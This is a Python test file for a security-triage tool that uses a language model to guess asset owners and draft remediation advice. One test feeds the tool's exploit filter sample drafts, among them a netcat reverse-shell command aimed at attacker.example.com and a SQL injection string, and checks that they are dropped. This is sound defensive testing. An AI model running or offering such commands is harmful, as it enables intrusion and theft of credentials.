# SPDX-License-Identifier: Apache-2.0
"""Tests for ownership guessing and remediation drafting."""

from __future__ import annotations

import json

import pytest
from support import LOCAL, PUBLIC, ScriptedGateway

from surfacematrix_triage.advise import (
    AdviceTriage,
    ChainedTriage,
    reads_like_exploitation,
)
from surfacematrix_triage.gateway import GatewayError
from surfacematrix_triage.triage import (
    DisabledTriage,
    Finding,
    SkipReason,
    TriageOutcome,
    TriageResult,
)


def exposures(*pairs: tuple[str, str]) -> list[Finding]:
    """Build findings as (dedup_key, asset_value) pairs."""
    return [
        Finding(
            dedup_key=key,
            asset_value=asset,
            title=f"finding {key}",
            severity_raw="high",
            tier="P2",
            score=62.5,
        )
        for key, asset in pairs
    ]


def ownership_reply(*entries: tuple[str, str, float]) -> str:
    return json.dumps(
        [
            {"asset_value": asset, "owner_guess": owner, "confidence": confidence}
            for asset, owner, confidence in entries
        ]
    )


def remediation_reply(*entries: tuple[str, str]) -> str:
    return json.dumps(
        [{"dedup_key": key, "remediation": text} for key, text in entries]
    )


class TestOwnership:
    def test_guesses_are_attached_to_every_finding_on_the_asset(self) -> None:
        gateway = ScriptedGateway(
            replies=[
                ownership_reply(("api.example.com", "platform team", 0.7)),
                remediation_reply(("a", "restrict the panel to the VPN")),
            ]
        )

        outcome = AdviceTriage(client=gateway, config=LOCAL).judge(
            exposures(("a", "api.example.com"), ("b", "api.example.com"))
        )

        assert {result.dedup_key for result in outcome.results} == {"a", "b"}
        assert all(
            result.ownership_guess == "platform team" for result in outcome.results
        )
        assert all(result.ownership_confidence == 0.7 for result in outcome.results)

    def test_one_call_covers_all_assets(self) -> None:
        gateway = ScriptedGateway(
            replies=[
                ownership_reply(
                    ("a.example.com", "team a", 0.6), ("b.example.com", "team b", 0.6)
                ),
                remediation_reply(("a", "patch it"), ("b", "patch it")),
            ]
        )

        AdviceTriage(client=gateway, config=LOCAL).judge(
            exposures(("a", "a.example.com"), ("b", "b.example.com"))
        )

        sent = json.loads(gateway.requests[0].messages[1].content)
        assert [entry["asset_value"] for entry in sent] == [
            "a.example.com",
            "b.example.com",
        ]

    def test_a_guess_for_an_unasked_asset_is_dropped(self) -> None:
        gateway = ScriptedGateway(
            replies=[
                ownership_reply(("elsewhere.example.com", "someone", 0.9)),
                remediation_reply(("a", "patch it")),
            ]
        )

        outcome = AdviceTriage(client=gateway, config=LOCAL).judge(
            exposures(("a", "api.example.com"))
        )

        assert outcome.results[0].ownership_guess == ""

    @pytest.mark.parametrize("confidence", [-1, 2, "high", None])
    def test_an_unusable_confidence_is_dropped_but_the_guess_kept(
        self, confidence: object
    ) -> None:
        gateway = ScriptedGateway(
            replies=[
                json.dumps(
                    [
                        {
                            "asset_value": "api.example.com",
                            "owner_guess": "platform team",
                            "confidence": confidence,
                        }
                    ]
                ),
                remediation_reply(("a", "patch it")),
            ]
        )

        outcome = AdviceTriage(client=gateway, config=LOCAL).judge(
            exposures(("a", "api.example.com"))
        )

        assert outcome.results[0].ownership_guess == "platform team"
        assert outcome.results[0].ownership_confidence is None


class TestRemediation:
    def test_drafts_are_limited_to_the_top_exposures(self) -> None:
        gateway = ScriptedGateway(
            replies=[
                ownership_reply(("api.example.com", "platform team", 0.5)),
                remediation_reply(("a", "patch a")),
            ]
        )

        AdviceTriage(client=gateway, config=LOCAL, draft_count=1).judge(
            exposures(("a", "api.example.com"), ("b", "api.example.com"))
        )

        drafted = json.loads(gateway.requests[1].messages[1].content)
        assert [entry["dedup_key"] for entry in drafted] == ["a"]

    def test_drafting_can_be_turned_off_entirely(self) -> None:
        gateway = ScriptedGateway(
            replies=[ownership_reply(("api.example.com", "platform team", 0.5))]
        )

        outcome = AdviceTriage(client=gateway, config=LOCAL, draft_count=0).judge(
            exposures(("a", "api.example.com"))
        )

        # Only the ownership call was made.
        assert len(gateway.requests) == 1
        assert outcome.results[0].remediation_draft == ""

    def test_a_draft_for_an_unasked_exposure_is_dropped(self) -> None:
        gateway = ScriptedGateway(
            replies=[
                ownership_reply(("api.example.com", "platform team", 0.5)),
                remediation_reply(("smuggled", "do something")),
            ]
        )

        outcome = AdviceTriage(client=gateway, config=LOCAL).judge(
            exposures(("a", "api.example.com"))
        )

        assert outcome.results[0].remediation_draft == ""

    @pytest.mark.parametrize(
        "draft",
        [
            "Use this proof-of-concept to confirm: curl ...",
            "To exploit the panel, send the following payload",
            "Open a reverse shell to verify access",
            "Run nc -e /bin/sh attacker.example.com 4444",
            "Try ' UNION SELECT username, password FROM users --",
        ],
    )
    def test_a_draft_that_reads_like_exploitation_is_dropped(self, draft: str) -> None:
        # A defensive tool must not be the thing that hands someone an
        # exploit, even when a model volunteers one.
        gateway = ScriptedGateway(
            replies=[
                ownership_reply(("api.example.com", "platform team", 0.5)),
                remediation_reply(("a", draft)),
            ]
        )

        outcome = AdviceTriage(client=gateway, config=LOCAL).judge(
            exposures(("a", "api.example.com"))
        )

        assert outcome.results[0].remediation_draft == ""

    @pytest.mark.parametrize(
        "draft",
        [
            "Restrict /admin to the VPN and rotate the exposed credential.",
            "Upgrade Log4j2 to 2.17.1 or set log4j2.formatMsgNoLookups=true.",
            "Disable directory listing in the nginx location block.",
        ],
    )
    def test_ordinary_remediation_is_kept(self, draft: str) -> None:
        assert not reads_like_exploitation(draft)

    def test_every_draft_carries_a_replay_id(self) -> None:
        gateway = ScriptedGateway(
            replies=[
                ownership_reply(("api.example.com", "platform team", 0.5)),
                remediation_reply(("a", "restrict the panel")),
            ]
        )

        outcome = AdviceTriage(client=gateway, config=LOCAL).judge(
            exposures(("a", "api.example.com"))
        )

        assert outcome.results[0].replay_id.startswith("rpl_")


class TestAdviceDegradation:
    def test_a_gateway_failure_degrades_to_a_reported_skip(self) -> None:
        gateway = ScriptedGateway(
            chat_error=GatewayError("internal", "connection refused")
        )

        outcome = AdviceTriage(client=gateway, config=LOCAL).judge(
            exposures(("a", "api.example.com"))
        )

        assert outcome.skipped
        assert outcome.skip_reason is SkipReason.GATEWAY_UNAVAILABLE

    def test_a_public_egress_refusal_keeps_its_reason(self) -> None:
        gateway = ScriptedGateway(
            chat_error=GatewayError("public_egress_disabled", "public egress is off")
        )

        outcome = AdviceTriage(client=gateway, config=PUBLIC).judge(
            exposures(("a", "api.example.com"))
        )

        assert outcome.skip_reason is SkipReason.PUBLIC_EGRESS_DISABLED

    def test_no_findings_means_no_call(self) -> None:
        gateway = ScriptedGateway()

        outcome = AdviceTriage(client=gateway, config=LOCAL).judge([])

        assert gateway.requests == []
        assert outcome.results == []


class TestChaining:
    def test_verdicts_from_both_stages_are_merged(self) -> None:
        denoise = _StubTriage(
            TriageOutcome(
                results=[
                    TriageResult(
                        dedup_key="a",
                        false_positive_confidence=0.2,
                        model="llama3.1",
                        replay_id="rpl_denoise",
                    )
                ]
            )
        )
        advice = _StubTriage(
            TriageOutcome(
                results=[
                    TriageResult(
                        dedup_key="a",
                        ownership_guess="platform team",
                        remediation_draft="restrict the panel",
                        model="llama3.1",
                        replay_id="rpl_advice",
                    )
                ]
            )
        )

        outcome = ChainedTriage(stages=(denoise, advice)).judge(
            exposures(("a", "api.example.com"))
        )

        assert len(outcome.results) == 1
        merged = outcome.results[0]
        assert merged.false_positive_confidence == 0.2
        assert merged.ownership_guess == "platform team"
        assert merged.remediation_draft == "restrict the panel"

    def test_one_stage_skipping_does_not_erase_the_other(self) -> None:
        # Denoising can be unavailable while drafting works; the operator
        # should still get what could be obtained.
        working = _StubTriage(
            TriageOutcome(results=[TriageResult(dedup_key="a", is_duplicate=True)])
        )
        skipping = DisabledTriage(reason=SkipReason.GATEWAY_UNAVAILABLE, detail="down")

        outcome = ChainedTriage(stages=(skipping, working)).judge(
            exposures(("a", "api.example.com"))
        )

        assert not outcome.skipped
        assert len(outcome.results) == 1
        assert "partial" in outcome.detail

    def test_every_stage_skipping_reports_the_first_reason(self) -> None:
        outcome = ChainedTriage(
            stages=(
                DisabledTriage(reason=SkipReason.PUBLIC_EGRESS_DISABLED, detail="no"),
                DisabledTriage(reason=SkipReason.GATEWAY_UNAVAILABLE, detail="down"),
            )
        ).judge(exposures(("a", "api.example.com")))

        assert outcome.skipped
        assert outcome.skip_reason is SkipReason.PUBLIC_EGRESS_DISABLED


class _StubTriage:
    """A stage that returns a fixed outcome."""

    def __init__(self, outcome: TriageOutcome) -> None:
        self._outcome = outcome

    def judge(self, findings: list[Finding]) -> TriageOutcome:
        del findings

        return self._outcome
